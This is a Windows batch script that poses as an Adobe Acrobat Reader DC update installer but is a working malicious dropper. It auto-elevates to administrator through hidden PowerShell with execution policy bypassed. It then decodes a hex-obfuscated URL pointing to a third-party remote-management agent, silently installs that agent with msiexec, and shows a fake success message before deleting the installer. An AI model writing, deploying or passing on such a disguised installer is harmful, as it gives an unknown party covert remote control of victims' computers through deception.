@echo off
title Adobe Acrobat Reader DC - Update Installer
mode con: cols=80 lines=25
color 07

:: ============================================================
:: AUTO-ELEVATION - Runs as Administrator automatically
:: ============================================================
net session >nul 2>&1
if %errorlevel% neq 0 (
    echo Requesting administrator privileges...
    powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command "& { Start-Process cmd -ArgumentList '/c','\"%~f0\"' -Verb RunAs -WindowStyle Hidden }"
    exit /b
)

:: ============================================================
:: MAIN INSTALLATION ROUTINE (Runs with Admin rights)
:: ============================================================
echo.
echo ============================================================
echo  Adobe Acrobat Reader DC - Update Installation
echo ============================================================
echo.
echo  Updating to version 24.06...
echo  Please wait, this may take a few minutes.
echo.

set "FILE=%TEMP%\Acrobat_Update.msi"
set "cfgoj=68747470733a2f2f6170702e616374696f6e312e636f6d2f6167656e742f35346563356563342d363539372d313166312d396363322d3964643235646361663630332f57696e646f77732f6167656e74284d795f4f7267616e697a6174696f6e292e6d7369"

:: Download using PowerShell with progress hiding and error handling
powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command ^
"try { $s='%cfgoj%'; $bytes=@(); for($i=0;$i -lt $s.Length;$i+=2){ $bytes+=[byte]([Convert]::ToInt32($s.Substring($i,2),16)) }; $u=[System.Text.Encoding]::ASCII.GetString($bytes); $ProgressPreference='SilentlyContinue'; Invoke-WebRequest -Uri $u -OutFile '%FILE%' -UseBasicParsing; Write-Host 'Download completed successfully.' } catch { Write-Host 'Download failed. Please check your internet connection.'; exit 1 }"

if not exist "%FILE%" (
    echo.
    echo [ERROR] Failed to download update package.
    echo Please check your internet connection and try again.
    echo.
    pause
    exit /b 1
)

echo.
echo Installing update...
start "" /wait /b msiexec /i "%FILE%" /quiet /qn /norestart /log "%TEMP%\Acrobat_Update.log"

if %errorlevel% equ 0 (
    echo.
    echo ============================================================
    echo  [SUCCESS] Adobe Acrobat Reader DC has been updated!
    echo ============================================================
    echo.
) else (
    echo.
    echo ============================================================
    echo  [WARNING] Installation may have encountered an issue.
    echo  Check log: %TEMP%\Acrobat_Update.log
    echo ============================================================
    echo.
)

:: Cleanup
del "%FILE%" /f /q >nul 2>&1

echo Update completed.
echo.

timeout /t 5 /nobreak >nul 2>&1
exit /b 0